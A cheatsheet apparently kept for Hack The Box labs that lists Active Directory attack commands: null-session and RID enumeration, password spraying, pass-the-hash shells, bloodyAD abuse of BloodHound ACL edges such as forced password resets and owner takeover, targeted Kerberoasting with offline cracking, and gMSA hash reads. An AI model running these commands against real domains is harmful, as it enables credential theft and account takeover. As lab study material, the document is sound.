+++
title = "Active Directory"
date = 2026-11-26T12:00:00+00:00
draft = false
weight = 70
tags = ["cheatsheet", "reference"]
categories = ["HTB"]
summary = "Early AD moves, BloodHound ACL-edge abuse, targeted Kerberoast, gMSA, Recycle Bin, clock skew."
ShowToc = true
+++

## Active Directory — early moves

```bash
# SMB: null / guest, shares, RID brute
nxc smb $IP -u '' -p '' --shares
nxc smb $IP -u '' -p '' --rid-brute        # user list even when shares are locked
lookupsid.py anonymous@$DOMAIN             # alt RID cycling

# Password spray: username == password (one try per account = lockout-safe)
nxc smb $IP -u users.txt -p users_lower.txt --no-bruteforce --continue-on-success
#   remember: AD usernames are case-INsensitive, passwords are case-SENSITIVE → spray both cases

# Check what a cred can do
nxc winrm $IP -u user -p pass      # (Pwn3d!) = evil-winrm works
nxc ldap  $IP -u user -p pass --users
ldapdomaindump -u 'DOMAIN\user' -p pass $IP   # read domain_users_by_group.html for group membership

# Shell
evil-winrm -i $IP -u user -p pass
evil-winrm -i $IP -u user -H <NTLM_hash>      # pass-the-hash (no password needed)
```

---

## BloodHound ACL-edge → abuse (bloodyAD)

You own a principal and BloodHound shows an outbound edge. Each edge has one matching move.
bloodyAD shape: `bloodyAD -d $DOMAIN -u <you> -p <pw|:NThash> -H $IP <action> <args>`
(`-p ':<hash>'` = pass-the-hash; single-quote `DOMAIN\user` and anything with `$`/`!`).

| BloodHound edge | What it lets you do | bloodyAD |
|---|---|---|
| **WriteSPN** | make target Kerberoastable | `set object <target> servicePrincipalName -v 'cifs/x.$DOMAIN'` |
| **AddSelf / AddMember** | join a group → inherit its rights | `add groupMember <GROUP> <you>` |
| **ForceChangePassword** | reset target's pw (no old pw) | `set password <target> 'NewPass123!'` |
| **GenericAll / GenericWrite** | full control → reset pw, write attrs | `set password <target> 'NewPass123!'` |
| **WriteOwner** | 3-step: own → grant → act (below) | see WriteOwner dance |
| **Owns / WriteDacl** | write yourself an ACE | `add genericAll <target> <you>` |

```bash
# WriteOwner dance (owning ≠ modifying — you get the implicit right to rewrite the DACL):
bloodyAD ... set owner <target> <you>          # 1. become owner  -> "Old owner ... is now replaced"
bloodyAD ... add genericAll <target> <you>     # 2. grant yourself full control
bloodyAD ... set password <target> 'NewPass123!'   # 3. now act      -> "Password changed successfully!"

# --bak on 'set object' prints the restore command — tidy up writes afterwards.
```

---

## Targeted Kerberoast (WriteSPN)

```bash
bloodyAD ... set object <user> servicePrincipalName -v 'cifs/fake.$DOMAIN'   # write a bogus SPN
impacket-GetUserSPNs -request-user <user> -dc-ip $IP -outputfile h.krb5tgs "$DOMAIN/you:pw"
#   -outputfile avoids shell $-expansion mangling the $krb5tgs$ string (never echo it in "double quotes")
john h.krb5tgs --wordlist=<wordlists>/rockyou.txt         # (or hashcat -m 13100)
bloodyAD ... set object <user> servicePrincipalName -v    # -v with no value = delete the SPN (cleanup)
```
Note: `GetUserSPNs` only roasts accounts that already have an SPN — "No entries found!" means write one first.

---

## gMSA password read (ReadGMSAPassword edge)

```bash
nxc ldap $DOMAIN -u <you> -p <pw> --gmsa      # prints NTLM: <hash> for the gMSA$ account — usable directly (no cracking)
```
A gMSA's pw is AD-managed in `msDS-ManagedPassword`; reading it = you get the NT hash.

---

## AD Recycle Bin (deleted / tombstoned objects)

Empty OU you control + a box that hints at "deleted/tomb" → look in the Recycle Bin. Deleted objects are
hidden without the Show-Deleted control, and you must search the `CN=Deleted Objects` container directly:
```bash
bloodyAD ... get search --base 'CN=Deleted Objects,DC=<d>,DC=<tld>' --filter '(objectClass=*)' \
  --attr distinguishedName,sAMAccountName,lastKnownParent -c 1.2.840.113556.1.4.2065
#   (a plain (isDeleted=TRUE) subtree search returns nothing without -c 1.2.840.113556.1.4.2065)
```
`lastKnownParent` tells you which OU it belonged to. Restore from a WinRM shell (AD module) — it goes back
to that parent; if several decoys share a name, only one is right, so restore → inspect → delete → retry:
```powershell
Restore-ADObject -Identity <objectGUID>        # GUID = the bit after CN=name\0ADEL:
Remove-ADObject  -Identity <objectGUID>        # undo a wrong guess (name must be unique)
```

---

## Kerberos clock skew

Symptom: `KRB_AP_ERR_SKEW` / clock errors from certipy/impacket.
```bash
sudo ntpdate $DOMAIN        # sets system clock to DC
```
If the clock keeps reverting (VM host forces guest time), don't fight it — wrap the command:
```bash
faketime -f '+7h' certipy ... -dc-ip $IP     # offset only this command's view of time
```
Tune the offset (`+7h`, `-7h`, `+6h55m`) on a `certipy find` until the skew error clears, then reuse it on every step.
